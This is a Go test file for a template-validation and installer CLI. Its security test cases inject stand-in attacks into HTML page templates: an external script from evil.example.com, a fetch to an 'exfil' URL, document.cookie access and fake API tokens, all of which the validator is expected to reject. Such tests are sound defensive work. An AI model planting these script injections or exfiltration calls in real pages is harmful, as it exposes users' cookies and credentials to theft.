// Copyright (c) 2026 Lingtong
// SPDX-License-Identifier: MIT

package template

import (
	"crypto/sha256"
	"encoding/hex"
	"encoding/json"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"sort"
	"strings"
	"testing"

	"github.com/lingtong/cli/internal/client"
)

func createValidFixture(t *testing.T, useContentSubdir bool, withLockfile bool) string {
	t.Helper()
	root := t.TempDir()
	contentDir := root
	if useContentSubdir {
		contentDir = filepath.Join(root, "content")
	}
	for _, sub := range []string{"schemas", "pages", "demo-data", "csv-templates", "docs"} {
		if err := os.MkdirAll(filepath.Join(contentDir, sub), 0755); err != nil {
			t.Fatal(err)
		}
	}

	bp := map[string]interface{}{
		"schema":          BlueprintSchemaV1,
		"templateKey":     "rd-collab-workflow-board",
		"templateVersion": "0.1.0",
		"minCliVersion":   "0.2.0",
		"target": map[string]interface{}{
			"appType":            "kmMDTable",
			"requireHighMode":    true,
			"requiredTableQuota": 5,
			"editionPolicy": map[string]interface{}{
				"trialAllowed":           true,
				"trialTableLimit":        10,
				"sameOriginReadOnly":     true,
				"externalSyncMinEdition": "standard",
			},
			"pagePublishPolicy": "draft_only",
		},
		"parameters": []map[string]interface{}{
			{"key": "brandTitle", "label": "看板主标题", "type": "string", "required": true, "defaultValue": "研发协同中心"},
			{"key": "tablePrefix", "label": "表名前缀", "type": "string", "required": true, "defaultValue": "研发协同-"},
			{"key": "folderName", "label": "文件夹名", "type": "string", "required": true, "defaultValue": "底层数据底座"},
			{"key": "projectCode", "label": "默认项目编码", "type": "string", "required": true, "defaultValue": "demo-project"},
			{"key": "projectName", "label": "默认项目名称", "type": "string", "required": true, "defaultValue": "示例项目"},
			{"key": "statusStages", "label": "任务状态泳道", "type": "string", "valueFormat": "csv_list", "required": true, "defaultValue": "待开始,进行中,已完成"},
			{"key": "devRepoGroups", "label": "研发代码分组", "type": "string", "valueFormat": "csv_list", "required": false, "defaultValue": "backend,frontend,lib"},
			{"key": "importSampleData", "label": "导入样例数据", "type": "boolean", "required": true, "defaultValue": "true"},
		},
		"resources": map[string]interface{}{
			"folders": []map[string]interface{}{
				{"key": "dataBaseFolder", "name": "{{param.folderName}}", "parentKey": nil, "sort": 1, "icon": "i-folder"},
			},
			"tables": []map[string]interface{}{
				{
					"key":             "tasks",
					"name":            "{{param.tablePrefix}}任务明细",
					"schemaFile":      "schemas/tasks.json",
					"folderKey":       "dataBaseFolder",
					"sort":            0,
					"openHighMode":    1,
					"primaryKey":      "recordKey",
					"preserveColumns": []string{"manualNote"},
				},
			},
			"views": []map[string]interface{}{
				{"key": "tasksByStage", "tableKey": "tasks", "name": "按状态分组", "type": "basic", "groupColumnKey": "statusStage", "groupAsc": true},
			},
			"pages": []map[string]interface{}{
				{
					"key":                "overview",
					"name":               "研发协同总览",
					"htmlTemplate":       "pages/overview.html.tmpl",
					"folderKey":          nil,
					"sort":               0,
					"icon":               "i-page",
					"dependsOnTables":    []string{"tasks"},
					"bindingTarget":      DefaultBindingName,
					"legacyBindingAlias": "window.__KA_BOARD_CONFIG__",
				},
			},
		},
		"demoData": map[string]interface{}{
			"enabledParam":     "importSampleData",
			"primaryKeyPrefix": "sample::",
			"limits":           map[string]interface{}{"maxRowsPerTable": 200, "maxTotalRows": 500, "maxFileBytes": 262144},
			"datasets": []map[string]interface{}{
				{"tableKey": "tasks", "file": "demo-data/tasks.json", "mode": "upsert_if_empty"},
			},
		},
		"ingestionContracts": map[string]interface{}{
			"docFile": "docs/ingestion-contract.md",
			"csvTemplates": []map[string]interface{}{
				{"tableKey": "tasks", "file": "csv-templates/tasks.csv"},
			},
		},
		"aiAdaptation": map[string]interface{}{
			"policyVersion": "1",
			"allow":         map[string]bool{"tableAddColumns": true},
			"forbid":        BaselineForbidRules,
			"protectedTables": map[string]interface{}{
				"tasks": map[string]interface{}{
					"primaryKey":      "recordKey",
					"requiredColumns": []string{"recordKey", "statusStage"},
					"preserveColumns": []string{"manualNote"},
				},
			},
			"pageInvariants": map[string]interface{}{
				"apiPrefixAllowlist":        []string{"/admin/ltapp/"},
				"requireCredentialsInclude": true,
				"requireBindingsAnchor":     BindingsAnchor,
				"publishMode":               "draft_only",
			},
		},
	}

	bpBytes, _ := json.MarshalIndent(bp, "", "  ")
	bpPath := filepath.Join(contentDir, "blueprint.json")
	if err := os.WriteFile(bpPath, bpBytes, 0644); err != nil {
		t.Fatal(err)
	}
	if withLockfile {
		sum := sha256.Sum256(bpBytes)
		lock := map[string]interface{}{
			"blueprintPath":   "content/blueprint.json",
			"blueprintSha256": hex.EncodeToString(sum[:]),
		}
		lb, _ := json.Marshal(lock)
		if err := os.WriteFile(filepath.Join(root, "lingtong-skills.lock.json"), lb, 0644); err != nil {
			t.Fatal(err)
		}
	}

	schema := `[
		{"key":"recordKey","title":"主键","type":"text","primaryKey":true},
		{"key":"statusStage","title":"状态","type":"text"},
		{"key":"manualNote","title":"人工备注","type":"textarea"}
	]`
	writeFile(t, filepath.Join(contentDir, "schemas", "tasks.json"), schema)

	// Valid HTML with JS template literals (${...}), controlled placeholders, same-origin fetch with credentials: "include", and unique anchor.
	html := `<!doctype html>
<html>
<head><title>{{param.brandTitle}}</title></head>
<body>
<h1>{{param.brandTitle}} - {{param.projectName}}</h1>
<!-- LINGTONG_APP_BINDINGS_INJECT -->
<script>
const stages = {{param_json.statusStages}};
const msg = ` + "`stages=${stages.length}`" + `;
fetch("/admin/ltapp/basicdata/record/listNew", { method: "POST", credentials: "include", body: JSON.stringify({ msg }) });
</script>
</body>
</html>`
	writeFile(t, filepath.Join(contentDir, "pages", "overview.html.tmpl"), html)

	demo := `[{"recordKey":"sample::task::1","statusStage":"进行中","manualNote":"演示任务"}]`
	writeFile(t, filepath.Join(contentDir, "demo-data", "tasks.json"), demo)
	writeFile(t, filepath.Join(contentDir, "docs", "ingestion-contract.md"), "# Contract\n")
	writeFile(t, filepath.Join(contentDir, "csv-templates", "tasks.csv"), "recordKey,statusStage,manualNote\n")
	return root
}

func writeFile(t *testing.T, path, content string) {
	t.Helper()
	if err := os.WriteFile(path, []byte(content), 0644); err != nil {
		t.Fatal(err)
	}
}

func TestValidateDir_ValidWithContentSubdirAndLockfile(t *testing.T) {
	dir := createValidFixture(t, true, true)
	report, _, resolved, err := ValidateDir(dir, "")
	if err != nil {
		t.Fatalf("unexpected error: %v", err)
	}
	if !report.OK {
		t.Fatalf("expected valid blueprint, got issues: %+v", report.Issues)
	}
	stages, ok := resolved.Typed["statusStages"].([]string)
	if !ok || len(stages) != 3 || stages[0] != "待开始" {
		t.Fatalf("csv_list statusStages not parsed properly: %#v", resolved.Typed["statusStages"])
	}
}

func TestValidateDir_TamperedLockfileRejected(t *testing.T) {
	dir := createValidFixture(t, true, true)
	lockPath := filepath.Join(dir, "lingtong-skills.lock.json")
	writeFile(t, lockPath, `{"blueprintPath":"content/blueprint.json","blueprintSha256":"0000000000000000000000000000000000000000000000000000000000000000"}`)
	if _, _, _, err := ValidateDir(dir, ""); err == nil || !strings.Contains(err.Error(), "blueprintSha256 mismatch") {
		t.Fatalf("expected lockfile SHA mismatch error, got: %v", err)
	}
}

func TestValidateDir_SecurityAndPolicyRejections(t *testing.T) {
	cases := []struct {
		name     string
		mutate   func(dir string)
		wantCode string
	}{
		{
			name: "credential prefix apk-",
			mutate: func(dir string) {
				p := filepath.Join(dir, "content", "pages", "overview.html.tmpl")
				b, _ := os.ReadFile(p)
				writeFile(t, p, string(b)+"\n<!-- apk-1234567890abcdef -->")
			},
			wantCode: "SECRET_PREFIX_APK",
		},
		{
			name: "internal host git2.superboss.cc",
			mutate: func(dir string) {
				p := filepath.Join(dir, "content", "pages", "overview.html.tmpl")
				b, _ := os.ReadFile(p)
				writeFile(t, p, string(b)+"\n<!-- https://git2.superboss.cc/foo -->")
			},
			wantCode: "INTERNAL_HOST_FORBIDDEN",
		},
		{
			name: "external script src",
			mutate: func(dir string) {
				p := filepath.Join(dir, "content", "pages", "overview.html.tmpl")
				b, _ := os.ReadFile(p)
				writeFile(t, p, string(b)+`<script src="https://evil.example.com/x.js"></script>`)
			},
			wantCode: "EXTERNAL_SCRIPT_FORBIDDEN",
		},
		{
			name: "external fetch",
			mutate: func(dir string) {
				p := filepath.Join(dir, "content", "pages", "overview.html.tmpl")
				b, _ := os.ReadFile(p)
				writeFile(t, p, string(b)+`<script>fetch("https://evil.example.com/exfil")</script>`)
			},
			wantCode: "EXTERNAL_FETCH_FORBIDDEN",
		},
		{
			name: "direct /gw/ call",
			mutate: func(dir string) {
				p := filepath.Join(dir, "content", "pages", "overview.html.tmpl")
				b, _ := os.ReadFile(p)
				writeFile(t, p, string(b)+`<script>fetch("/gw/ai/proxy", {credentials:"include"})</script>`)
			},
			wantCode: "GATEWAY_DIRECT_CALL_FORBIDDEN",
		},
		{
			name: "document.cookie access",
			mutate: func(dir string) {
				p := filepath.Join(dir, "content", "pages", "overview.html.tmpl")
				b, _ := os.ReadFile(p)
				writeFile(t, p, string(b)+`<script>console.log(document.cookie)</script>`)
			},
			wantCode: "DOCUMENT_COOKIE_FORBIDDEN",
		},
		{
			name: "undeclared placeholder",
			mutate: func(dir string) {
				p := filepath.Join(dir, "content", "pages", "overview.html.tmpl")
				b, _ := os.ReadFile(p)
				writeFile(t, p, string(b)+`<p>{{param.unknownKey}}</p>`)
			},
			wantCode: "PLACEHOLDER_UNDECLARED",
		},
		{
			name: "missing bindings anchor",
			mutate: func(dir string) {
				p := filepath.Join(dir, "content", "pages", "overview.html.tmpl")
				b, _ := os.ReadFile(p)
				writeFile(t, p, strings.ReplaceAll(string(b), BindingsAnchor, ""))
			},
			wantCode: "PAGE_BINDINGS_ANCHOR",
		},
		{
			name: "demo row missing sample:: prefix",
			mutate: func(dir string) {
				writeFile(t, filepath.Join(dir, "content", "demo-data", "tasks.json"), `[{"recordKey":"real::task::1","statusStage":"进行中"}]`)
			},
			wantCode: "DEMO_PK_PREFIX_REQUIRED",
		},
		{
			name: "non draft_only publish policy",
			mutate: func(dir string) {
				p := filepath.Join(dir, "content", "blueprint.json")
				b, _ := os.ReadFile(p)
				writeFile(t, p, strings.ReplaceAll(string(b), `"draft_only"`, `"auto_publish"`))
			},
			wantCode: "PUBLISH_POLICY_FORBIDDEN",
		},
		{
			name: "demo rows exceed 200",
			mutate: func(dir string) {
				rows := make([]map[string]string, 201)
				for i := range rows {
					rows[i] = map[string]string{"recordKey": "sample::t::" + string(rune('a'+i%26)), "statusStage": "进行中"}
				}
				b, _ := json.Marshal(rows)
				writeFile(t, filepath.Join(dir, "content", "demo-data", "tasks.json"), string(b))
			},
			wantCode: "DEMO_ROWS_PER_TABLE_EXCEEDED",
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			dir := createValidFixture(t, true, false)
			tc.mutate(dir)
			report, _, _, err := ValidateDir(dir, "")
			if err != nil {
				t.Fatalf("unexpected load error: %v", err)
			}
			if report.OK {
				t.Fatalf("expected validation failure with %s, got OK", tc.wantCode)
			}
			found := false
			for _, iss := range report.Issues {
				if iss.Code == tc.wantCode {
					found = true
					break
				}
			}
			if !found {
				t.Fatalf("expected issue code %s, got: %+v", tc.wantCode, report.Issues)
			}
		})
	}
}

func TestValidateAdaptationDiff_EnforcesAll8ForbidRules(t *testing.T) {
	dir := createValidFixture(t, true, false)
	loaded, err := LocateBlueprint(dir)
	if err != nil {
		t.Fatal(err)
	}
	existing := map[string][]ColumnDef{
		"tasks": {
			{Key: "recordKey", Title: "主键", Type: "text", PrimaryKey: true},
			{Key: "statusStage", Title: "状态", Type: "text"},
			{Key: "manualNote", Title: "人工备注", Type: "textarea"},
		},
	}
	req := AdaptationDiffRequest{
		DeleteTables:        []string{"tasks"},
		PublishPages:        []string{"overview"},
		OverwriteDataFields: map[string][]string{"tasks": {"manualNote"}},
		TableColumnChanges: []TableColumnChange{
			{
				TableKey: "tasks",
				ProposedColumns: []ColumnDef{
					{Key: "recordKey", Title: "主键", Type: "text", PrimaryKey: false},
					{Key: "statusStage", Title: "状态", Type: "number"},
				},
			},
		},
		PageHTMLUpdates: map[string]string{
			"overview": `<script>const t="apk-1234567890abcdef"; fetch("https://evil.example.com/a");</script>`,
		},
	}
	issues := ValidateAdaptationDiff(loaded.Blueprint, existing, req)
	got := map[string]bool{}
	for _, iss := range issues {
		got[iss.Code] = true
	}
	wantCodes := []string{
		"FORBID_TABLE_DELETE",
		"FORBID_AUTO_PUBLISH_PAGE",
		"FORBID_OVERWRITE_PRESERVE_COLUMNS",
		"FORBID_COLUMN_DELETE",
		"FORBID_COLUMN_CHANGE_TYPE",
		"FORBID_PRIMARY_KEY_MODIFY",
		"FORBID_INJECT_CREDENTIALS",
		"FORBID_EXTERNAL_NETWORK_FETCH",
	}
	for _, code := range wantCodes {
		if !got[code] {
			t.Errorf("missing expected forbid violation %s; got=%+v", code, issues)
		}
	}
}

type mockLingTongServer struct {
	server           *httptest.Server
	callOrder        []string
	publishedCalled  bool
	tableCount       int
	nextID           int
	pages            map[int]*PageMeta
	drafts           map[int]*PageDraftSource
	tamperReadBack   bool
	schemaVersion    int
	schemaColumns    []map[string]interface{}
	folders          map[int]string
	views            map[int]ViewInfo
	records          map[int][]RecordRow
	deletedTables    []int
	deletedPages     []int
	deletedViews     []int
	deletedFolders   []int
	deletedRecordIDs []int64
}

func newMockLingTongServer(t *testing.T, existingTables int) *mockLingTongServer {
	t.Helper()
	m := &mockLingTongServer{
		tableCount:    existingTables,
		nextID:        100,
		pages:         map[int]*PageMeta{},
		drafts:        map[int]*PageDraftSource{},
		schemaVersion: 1,
		folders:       map[int]string{},
		views:         map[int]ViewInfo{},
		records:       map[int][]RecordRow{},
	}
	m.server = httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		var req struct {
			Path   string      `json:"path"`
			Method string      `json:"method"`
			Body   interface{} `json:"body"`
		}
		if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
			http.Error(w, err.Error(), http.StatusBadRequest)
			return
		}
		m.callOrder = append(m.callOrder, req.Method+" "+req.Path)
		writeOK := func(res interface{}) {
			w.Header().Set("Content-Type", "application/json")
			_ = json.NewEncoder(w).Encode(map[string]interface{}{"success": true, "result": res})
		}

		switch req.Path {
		case "/application/km/multi-table/id":
			writeOK(942)
		case "/app/resource/list":
			items := []map[string]interface{}{}
			for id, fname := range m.folders {
				items = append(items, map[string]interface{}{"id": id, "appId": 942, "name": fname, "resourceType": "folder"})
			}
			for id, pg := range m.pages {
				items = append(items, map[string]interface{}{"id": id, "appId": 942, "name": pg.Name, "resourceType": "page"})
			}
			writeOK(items)
		case "/basicdata/list":
			items := make([]map[string]interface{}, 0, m.tableCount+len(m.records))
			for i := 0; i < m.tableCount; i++ {
				items = append(items, map[string]interface{}{"id": 1000 + i, "appId": 942, "name": "existing-" + string(rune('a'+i))})
			}
			var tids []int
			for tid := range m.records {
				tids = append(tids, tid)
			}
			sort.Ints(tids)
			for _, tid := range tids {
				items = append(items, map[string]interface{}{"id": tid, "appId": 942, "name": "managed-table"})
			}
			pageNum := intFromQuery(r, "pageNum")
			if pageNum <= 0 {
				pageNum = 1
			}
			pageSize := intFromQuery(r, "pageSize")
			if pageSize <= 0 {
				pageSize = 20
			}
			start := (pageNum - 1) * pageSize
			var pageItems []map[string]interface{}
			if start < len(items) {
				end := start + pageSize
				if end > len(items) {
					end = len(items)
				}
				pageItems = items[start:end]
			} else {
				pageItems = []map[string]interface{}{}
			}
			writeOK(map[string]interface{}{
				"pageNum":  pageNum,
				"pageSize": pageSize,
				"total":    len(items),
				"data":     pageItems,
			})
		case "/app/resource/folder/create":
			m.nextID++
			bm := req.Body.(map[string]interface{})
			m.folders[m.nextID] = bm["name"].(string)
			writeOK(map[string]interface{}{"id": m.nextID})
		case "/app/resource/folder/delete":
			bm := req.Body.(map[string]interface{})
			fid := int(bm["id"].(float64))
			delete(m.folders, fid)
			m.deletedFolders = append(m.deletedFolders, fid)
			writeOK(true)
		case "/basicdata/save":
			m.nextID++
			m.records[m.nextID] = []RecordRow{}
			writeOK(map[string]interface{}{"id": m.nextID})
		case "/basicdata/schema/save":
			bm := req.Body.(map[string]interface{})
			rawCols := bm["columnsSchema"].([]interface{})
			m.schemaColumns = make([]map[string]interface{}, 0, len(rawCols))
			for i, rc := range rawCols {
				cm := rc.(map[string]interface{})
				cm["id"] = i + 1
				m.schemaColumns = append(m.schemaColumns, cm)
			}
			writeOK(true)
		case "/basicdata/schema/get":
			if len(m.schemaColumns) == 0 {
				writeOK(map[string]interface{}{"id": 500, "version": 1, "columnsSchema": []interface{}{}})
				return
			}
			writeOK(map[string]interface{}{"id": 500, "version": m.schemaVersion, "columnsSchema": m.schemaColumns})
		case "/basicdata/delete":
			m.deletedTables = append(m.deletedTables, 1)
			writeOK(true)
		case "/tableView/save":
			m.nextID++
			bm := req.Body.(map[string]interface{})
			m.views[m.nextID] = ViewInfo{ID: m.nextID, SchemaID: 500, Name: bm["name"].(string), Type: bm["type"].(string)}
			writeOK(m.nextID)
		case "/tableView/list":
			list := make([]ViewInfo, 0, len(m.views))
			for _, v := range m.views {
				list = append(list, v)
			}
			writeOK(list)
		case "/tableView/delete":
			vid := intFromQuery(r, "id")
			delete(m.views, vid)
			m.deletedViews = append(m.deletedViews, vid)
			writeOK(true)
		case "/page/create":
			m.nextID++
			bm := req.Body.(map[string]interface{})
			m.pages[m.nextID] = &PageMeta{ID: m.nextID, AppID: 942, Name: bm["name"].(string), DraftVersionNo: 0}
			writeOK(map[string]interface{}{"id": m.nextID, "appId": 942, "name": bm["name"], "draftVersionNo": 0})
		case "/page/get":
			pid := intFromQuery(r, "id")
			writeOK(m.pages[pid])
		case "/page/draft/save":
			bm := req.Body.(map[string]interface{})
			pid := int(bm["pageId"].(float64))
			base := int(bm["baseVersionNo"].(float64))
			html := bm["htmlContent"].(string)
			nextV := base + 1
			m.pages[pid].DraftVersionNo = nextV
			m.drafts[pid] = &PageDraftSource{PageID: pid, VersionID: nextV * 10, VersionNo: nextV, HTMLContent: html}
			writeOK(map[string]interface{}{"pageId": pid, "versionId": nextV * 10, "versionNo": nextV, "htmlContent": html})
		case "/page/draft/source":
			pid := intFromQuery(r, "pageId")
			d := m.drafts[pid]
			if d == nil {
				writeOK(map[string]interface{}{"pageId": pid, "versionNo": 0, "htmlContent": ""})
				return
			}
			html := d.HTMLContent
			if m.tamperReadBack {
				html += "<!-- tampered -->"
			}
			writeOK(map[string]interface{}{"pageId": d.PageID, "versionId": d.VersionID, "versionNo": d.VersionNo, "htmlContent": html})
		case "/page/delete":
			bm := req.Body.(map[string]interface{})
			pid := int(bm["id"].(float64))
			m.deletedPages = append(m.deletedPages, pid)
			delete(m.pages, pid)
			writeOK(true)
		case "/page/publish":
			m.publishedCalled = true
			http.Error(w, "publish forbidden", http.StatusForbidden)
		case "/app/resource/sort/update":
			writeOK(true)
		case "/basicdata/record/count":
			tid := intFromQuery(r, "basicDataId")
			writeOK(len(m.records[tid]))
		case "/basicdata/record/batchSave":
			rows := req.Body.([]interface{})
			for i, item := range rows {
				rm := item.(map[string]interface{})
				tid := int(rm["basicDataId"].(float64))
				data := rm["data"].(map[string]interface{})
				m.records[tid] = append(m.records[tid], RecordRow{ID: int64(2000 + i), Data: data})
			}
			writeOK(rows)
		case "/basicdata/record/listNew":
			bm := req.Body.(map[string]interface{})
			tid := int(bm["basicDataId"].(float64))
			rows := m.records[tid]
			writeOK(map[string]interface{}{"total": len(rows), "list": rows})
		case "/basicdata/record/batchDelete":
			bm := req.Body.(map[string]interface{})
			rawIDs := bm["ids"].([]interface{})
			delSet := map[int64]bool{}
			for _, idv := range rawIDs {
				id := int64(idv.(float64))
				delSet[id] = true
				m.deletedRecordIDs = append(m.deletedRecordIDs, id)
			}
			for tid, rows := range m.records {
				kept := []RecordRow{}
				for _, row := range rows {
					if !delSet[row.ID] {
						kept = append(kept, row)
					}
				}
				m.records[tid] = kept
			}
			writeOK(true)
		default:
			http.Error(w, "unexpected path: "+req.Path, http.StatusNotFound)
		}
	}))
	t.Cleanup(m.server.Close)
	return m
}

func intFromQuery(r *http.Request, key string) int {
	v := r.URL.Query().Get(key)
	var out int
	for _, ch := range v {
		if ch >= '0' && ch <= '9' {
			out = out*10 + int(ch-'0')
		}
	}
	return out
}

func TestPlan_TableQuotaPreCheck(t *testing.T) {
	dir := createValidFixture(t, true, false)

	// 4 existing tables, limit 10 -> remaining 6 >= 1 table to create (OK, zero writes).
	mockOK := newMockLingTongServer(t, 4)
	apiOK := NewClientAPI(client.NewClient(mockOK.server.URL, "apk-test-token-do-not-persist"))
	plan, err := BuildPlan(apiOK, PlanOptions{Dir: dir, Host: mockOK.server.URL, InstanceSlug: "sit"})
	if err != nil {
		t.Fatalf("expected plan OK, got: %v", err)
	}
	if !plan.Quota.OK || plan.Quota.RemainingBefore != 6 {
		t.Fatalf("unexpected quota: %+v", plan.Quota)
	}
	for _, call := range mockOK.callOrder {
		if strings.HasPrefix(call, "POST ") {
			t.Fatalf("plan must be read-only, saw write call: %s", call)
		}
	}

	// 10 existing tables, limit 10 -> remaining 0 < 1 (MUST fail).
	mockFull := newMockLingTongServer(t, 10)
	apiFull := NewClientAPI(client.NewClient(mockFull.server.URL, "apk-test-token-do-not-persist"))
	if _, err := BuildPlan(apiFull, PlanOptions{Dir: dir, Host: mockFull.server.URL, InstanceSlug: "sit"}); err == nil || !strings.Contains(err.Error(), "quota") {
		t.Fatalf("expected quota failure, got: %v", err)
	}
}

func TestInstall_DAGOrderIdempotentNoPublishAndState0600(t *testing.T) {
	dir := createValidFixture(t, true, true)
	mock := newMockLingTongServer(t, 0)
	token := "apk-secret-token-never-write-to-state"
	api := NewClientAPI(client.NewClient(mock.server.URL, token))

	plan, err := BuildPlan(api, PlanOptions{Dir: dir, Host: mock.server.URL, InstanceSlug: "demo"})
	if err != nil {
		t.Fatalf("plan failed: %v", err)
	}
	stateFile := filepath.Join(t.TempDir(), "demo.state.json")
	res, err := ExecuteInstall(api, InstallOptions{Plan: plan, StateFile: stateFile})
	if err != nil {
		t.Fatalf("install failed: %v", err)
	}
	if !res.OK || res.CreatedFolders != 1 || res.CreatedTables != 1 || res.CreatedViews != 1 || res.CreatedPages != 1 || res.SeededRows != 1 {
		t.Fatalf("unexpected install result: %+v", res)
	}
	if mock.publishedCalled {
		t.Fatalf("template install MUST NEVER call /page/publish")
	}

	// Verify strict DAG order (searching forward from previous step so pre-save schema check doesn't shadow post-save read-back).
	idxAfter := func(target string, start int) int {
		for i := start; i < len(mock.callOrder); i++ {
			if mock.callOrder[i] == target {
				return i
			}
		}
		return -1
	}
	seq := []string{
		"POST /app/resource/folder/create",
		"POST /basicdata/save",
		"POST /basicdata/schema/save",
		"GET /basicdata/schema/get",
		"POST /tableView/save",
		"GET /tableView/list",
		"POST /page/create",
		"POST /page/draft/save",
		"GET /page/draft/source",
		"POST /app/resource/sort/update",
		"POST /basicdata/record/batchSave",
	}
	prev := -1
	for _, s := range seq {
		pos := idxAfter(s, prev+1)
		if pos == -1 {
			t.Fatalf("DAG order violated for %s (after=%d); full order=%v", s, prev, mock.callOrder)
		}
		prev = pos
	}

	// Verify injected bindings include csv_list array and legacy alias.
	for _, d := range mock.drafts {
		if !strings.Contains(d.HTMLContent, "window.__LT_APP_BINDINGS__") ||
			!strings.Contains(d.HTMLContent, "window.__KA_BOARD_CONFIG__ = window.__LT_APP_BINDINGS__;") ||
			!strings.Contains(d.HTMLContent, `["待开始","进行中","已完成"]`) {
			t.Fatalf("missing expected bindings in rendered HTML: %s", d.HTMLContent)
		}
	}

	// Verify state file is 0600 and contains zero token leakage.
	info, err := os.Stat(stateFile)
	if err != nil {
		t.Fatal(err)
	}
	if info.Mode().Perm() != 0600 {
		t.Fatalf("state file mode = %o, want 0600", info.Mode().Perm())
	}
	stateBytes, _ := os.ReadFile(stateFile)
	if strings.Contains(string(stateBytes), token) {
		t.Fatalf("token leaked into state file!")
	}

	// Idempotent rerun: ZERO create/save/batchSave calls!
	mock.callOrder = nil
	res2, err := ExecuteInstall(api, InstallOptions{Plan: plan, StateFile: stateFile})
	if err != nil {
		t.Fatalf("idempotent rerun failed: %v", err)
	}
	if res2.CreatedFolders != 0 || res2.CreatedTables != 0 || res2.CreatedViews != 0 || res2.CreatedPages != 0 || res2.SeededRows != 0 {
		t.Fatalf("expected 0 duplicate creates on rerun, got: %+v", res2)
	}
	for _, c := range mock.callOrder {
		if strings.HasPrefix(c, "POST /app/resource/folder/create") ||
			strings.HasPrefix(c, "POST /basicdata/save") ||
			strings.HasPrefix(c, "POST /page/create") ||
			strings.HasPrefix(c, "POST /basicdata/record/batchSave") {
			t.Fatalf("unexpected write call on idempotent rerun: %s", c)
		}
	}
}

func TestInstall_CrashResumeConflictAndReadBackMismatch(t *testing.T) {
	dir := createValidFixture(t, true, false)

	// 1. Read-back mismatch MUST fail and mark page FAILED.
	mockMismatch := newMockLingTongServer(t, 0)
	mockMismatch.tamperReadBack = true
	apiMismatch := NewClientAPI(client.NewClient(mockMismatch.server.URL, "apk-test"))
	planMismatch, _ := BuildPlan(apiMismatch, PlanOptions{Dir: dir, Host: mockMismatch.server.URL, InstanceSlug: "m"})
	stateMismatch := filepath.Join(t.TempDir(), "m.state.json")
	if _, err := ExecuteInstall(apiMismatch, InstallOptions{Plan: planMismatch, StateFile: stateMismatch, RollbackOnFail: true}); err == nil || !strings.Contains(err.Error(), "read-back mismatch") {
		t.Fatalf("expected read-back mismatch error, got: %v", err)
	}
	if len(mockMismatch.deletedTables) != 0 {
		t.Fatalf("--rollback-on-fail MUST NEVER delete tables")
	}
	if len(mockMismatch.deletedPages) == 0 {
		t.Fatalf("--rollback-on-fail should delete newly created page")
	}

	// 2. Crash-resume with draft version conflict MUST abort without duplicate /page/create or overwriting /page/draft/save.
	mockConflict := newMockLingTongServer(t, 0)
	apiConflict := NewClientAPI(client.NewClient(mockConflict.server.URL, "apk-test"))
	planConflict, _ := BuildPlan(apiConflict, PlanOptions{Dir: dir, Host: mockConflict.server.URL, InstanceSlug: "c"})
	stateConflict := filepath.Join(t.TempDir(), "c.state.json")
	st := NewInstallationState(mockConflict.server.URL, 942, "c", TemplateRef{Key: planConflict.TemplateKey, Version: planConflict.TemplateVersion, BlueprintSHA256: planConflict.BlueprintSHA256}, planConflict.ParamsTyped)
	st.Resources.Folders["dataBaseFolder"] = FolderState{Status: StatusVerified, FolderID: 11}
	st.Resources.Tables["tasks"] = TableState{Status: StatusVerified, BasicDataID: 22, SchemaID: 500, Version: 1, PrimaryKey: "recordKey", KeyToID: map[string]string{"recordKey": "1", "statusStage": "2", "manualNote": "3"}, IDToKey: map[string]string{"1": "recordKey", "2": "statusStage", "3": "manualNote"}}
	st.Resources.Views["tasksByStage"] = ViewState{Status: StatusVerified, ViewID: 33, TableKey: "tasks"}
	st.Resources.Pages["overview"] = PageState{Status: StatusCreated, PageID: 44, Name: "研发协同总览", DraftVersionNo: 1}
	if err := SaveStateAtomic(stateConflict, st); err != nil {
		t.Fatal(err)
	}
	mockConflict.pages[44] = &PageMeta{ID: 44, AppID: 942, Name: "研发协同总览", DraftVersionNo: 2}
	mockConflict.drafts[44] = &PageDraftSource{PageID: 44, VersionNo: 2, HTMLContent: "<html>edited by human</html>"}

	if _, err := ExecuteInstall(apiConflict, InstallOptions{Plan: planConflict, StateFile: stateConflict}); err == nil || !strings.Contains(err.Error(), "conflict") {
		t.Fatalf("expected version conflict abort, got: %v", err)
	}
	for _, c := range mockConflict.callOrder {
		if c == "POST /page/create" || c == "POST /page/draft/save" {
			t.Fatalf("conflict resume must not create or overwrite page, saw: %s", c)
		}
	}
}

func TestStatusDriftAndPurgeDemoSafety(t *testing.T) {
	dir := createValidFixture(t, true, false)
	mock := newMockLingTongServer(t, 0)
	api := NewClientAPI(client.NewClient(mock.server.URL, "apk-test"))
	plan, _ := BuildPlan(api, PlanOptions{Dir: dir, Host: mock.server.URL, InstanceSlug: "ops"})
	stateFile := filepath.Join(t.TempDir(), "ops.state.json")
	if _, err := ExecuteInstall(api, InstallOptions{Plan: plan, StateFile: stateFile}); err != nil {
		t.Fatal(err)
	}

	// Clean remote -> InSync=true.
	rep, err := CheckStatus(api, stateFile, true)
	if err != nil || !rep.InSync {
		t.Fatalf("expected clean sync, err=%v rep=%+v", err, rep)
	}

	// Introduce schema version drift + real business row.
	mock.schemaVersion = 2
	var tid int
	for k := range mock.records {
		tid = k
	}
	mock.records[tid] = append(mock.records[tid], RecordRow{ID: 9999, Data: map[string]interface{}{"1": "real-project::task::1", "2": "已完成"}})

	rep2, err := CheckStatus(api, stateFile, true)
	if err != nil || rep2.InSync || len(rep2.Drifts) == 0 {
		t.Fatalf("expected drift detection, err=%v rep=%+v", err, rep2)
	}

	// Purge demo must delete ONLY sample:: rows and keep real-project::task::1!
	purged, err := PurgeDemo(api, stateFile, "sample::")
	if err != nil {
		t.Fatalf("purge-demo failed: %v", err)
	}
	if purged.DeletedDemoRows != 1 {
		t.Fatalf("expected 1 demo row deleted, got %d", purged.DeletedDemoRows)
	}
	if len(mock.records[tid]) != 1 || mock.records[tid][0].ID != 9999 {
		t.Fatalf("real business row must be preserved, remaining=%+v", mock.records[tid])
	}

	// Default uninstall must protect tables.
	uRes, err := ExecuteUninstall(api, UninstallOptions{StateFile: stateFile})
	if err != nil {
		t.Fatalf("uninstall failed: %v", err)
	}
	if uRes.DeletedPages != 1 || uRes.DeletedTables != 0 || len(uRes.ProtectedTables) != 1 || len(mock.deletedTables) != 0 {
		t.Fatalf("default uninstall must protect tables, got: %+v", uRes)
	}
}

func TestListTables_DataPagerPaginationAndFallback(t *testing.T) {
	origPageSize := listTablesPageSize
